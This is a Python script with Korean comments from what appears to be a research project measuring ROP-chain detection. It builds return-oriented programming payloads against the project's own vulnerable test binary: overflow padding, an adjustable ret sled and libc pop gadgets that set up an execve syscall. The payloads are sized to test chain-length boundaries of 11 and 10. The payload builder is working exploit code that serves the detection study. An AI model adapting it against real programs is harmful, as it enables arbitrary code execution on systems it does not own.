#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
make_boundary.py — 경계 입력(ROP 페이로드) 생성기  [레인: collect / 담당: 안세진]

이슈 #13 체크리스트 3번: E1 경계 사례(연쇄 11·10)의 **실제** 트레이스.
make_f2_violation.py(12주차, main 병합)를 재사용해, ret 슬레드 개수만 바꿔
측정 연쇄 길이를 11 / 10 으로 맞춘 입력을 만든다.

경계 계산 (f2-violation 실제 수집 결과로 검증):
  측정 연쇄 = 1(vuln ret, 체인 점화 지점이 gadget으로 세짐)
            + N(ret 슬레드) + 3(pop rdi/rsi/rax)
  f2 는 N=14 → 1+14+3 = 18 이었다(results/w12/runs/f2-violation-real.after.json).
  따라서:
    연쇄 11 → N = 7  (1 + 7 + 3 = 11)
    연쇄 10 → N = 6  (1 + 6 + 3 = 10)
  ※ 합성(E90)은 vuln ret 이 없어 체인 항목 수 = 연쇄 길이(11개=11). 실제는 +1.
     이 "합성 vs 실제 +1 차이"가 E1 의 핵심 관찰이다.
  ※ 과거/미래 경계에서 ±1 오차가 날 수 있으므로, 수집 뒤 run_cases 로 실제
     chain_len 을 반드시 확인하고 필요하면 --sled 로 조정한다.

사용 (리포 루트에서):
  # 연쇄 11 입력
  python3 collect/make_boundary.py --scan --chain-len 11 --out collect/inputs/f3-boundary-11.txt
  # 연쇄 10 입력
  python3 collect/make_boundary.py --scan --chain-len 10 --out collect/inputs/f3-boundary-10.txt
  # 슬레드 개수를 직접 지정(미세 조정)
  python3 collect/make_boundary.py --scan --sled 7 --out collect/inputs/f3-boundary-11.txt
"""
import argparse
import sys
from pathlib import Path

# make_f2_violation 의 상수·함수를 그대로 재사용
try:
    from make_f2_violation import (  # 같은 collect/ 폴더
        BARE_RET,
        LIBC_BASE,
        POP_RAX_RET,
        POP_RDI_RET,
        POP_RSI_RET,
        SYSCALL_SITE,
        TRUSTED_CMD,
        VULN_BUF_TO_RET,
        p64,
        scan_libc,
    )
except ImportError:
    sys.stderr.write("make_f2_violation.py 를 같은 폴더(collect/)에 두세요.\n")
    raise

# execve 체인의 고정 길이: pop rdi, pop rsi, pop rax = 3 (syscall 은 gadget 아님)
POP_GADGETS = 3
# vuln 의 ret 이 체인 점화 지점에서 gadget 1개로 세짐
VULN_RET_COUNTED = 1


def sled_for_chain(chain_len: int) -> int:
    """원하는 측정 연쇄 길이 → ret 슬레드 개수."""
    n = chain_len - VULN_RET_COUNTED - POP_GADGETS
    if n < 0:
        raise SystemExit(f"chain-len {chain_len} 은 너무 짧다(최소 {VULN_RET_COUNTED+POP_GADGETS}).")
    return n


def build_payload(addrs: dict, sled: int) -> bytes:
    chain = b"A" * VULN_BUF_TO_RET
    chain += p64(addrs["ret"]) * sled
    chain += p64(addrs["pop_rdi"]) + p64(TRUSTED_CMD)
    chain += p64(addrs["pop_rsi"]) + p64(0)
    chain += p64(addrs["pop_rax"]) + p64(59)
    chain += p64(addrs["syscall_site"])
    return chain


def main(argv=None):
    ap = argparse.ArgumentParser(description="rop_vault 경계 입력 생성")
    ap.add_argument("--out", required=True, help="출력 입력 파일 경로")
    ap.add_argument("--chain-len", type=int, default=None,
                    help="원하는 측정 연쇄 길이(11 또는 10). --sled 와 택일")
    ap.add_argument("--sled", type=int, default=None,
                    help="ret 슬레드 개수를 직접 지정(미세 조정용)")
    ap.add_argument("--scan", action="store_true",
                    help="sysroot libc 에서 gadget 주소 직접 스캔(권장)")
    ap.add_argument("--sysroot-libc",
                    default="target/sysroot/lib/x86_64-linux-gnu/libc.so.6")
    ap.add_argument("--libc-base", default=hex(LIBC_BASE))
    args = ap.parse_args(argv)

    if args.sled is not None:
        sled = args.sled
        target = sled + VULN_RET_COUNTED + POP_GADGETS
    elif args.chain_len is not None:
        sled = sled_for_chain(args.chain_len)
        target = args.chain_len
    else:
        raise SystemExit("--chain-len 또는 --sled 중 하나를 주세요.")

    if args.scan:
        base = int(args.libc_base, 16)
        g = scan_libc(Path(args.sysroot_libc), base)
        addrs = {"pop_rdi": g["pop_rdi"], "pop_rsi": g["pop_rsi"],
                 "pop_rax": g["pop_rax"], "ret": g["ret"],
                 "syscall_site": g["syscall_site"]}
    else:
        addrs = {"pop_rdi": POP_RDI_RET, "pop_rsi": POP_RSI_RET,
                 "pop_rax": POP_RAX_RET, "ret": BARE_RET,
                 "syscall_site": SYSCALL_SITE}

    payload = build_payload(addrs, sled)
    out = Path(args.out)
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_bytes(payload)

    print(f"[make_boundary] wrote {out} ({len(payload)} bytes)")
    print(f"  ret 슬레드      : {sled} 개")
    print(f"  목표 측정 연쇄  : {target}  (= vuln ret 1 + 슬레드 {sled} + pop 3)")
    print("  ※ 수집 뒤 run_cases 로 실제 chain_len 을 확인하고, 다르면 --sled 로 조정")
    return 0


if __name__ == "__main__":
    sys.exit(main())
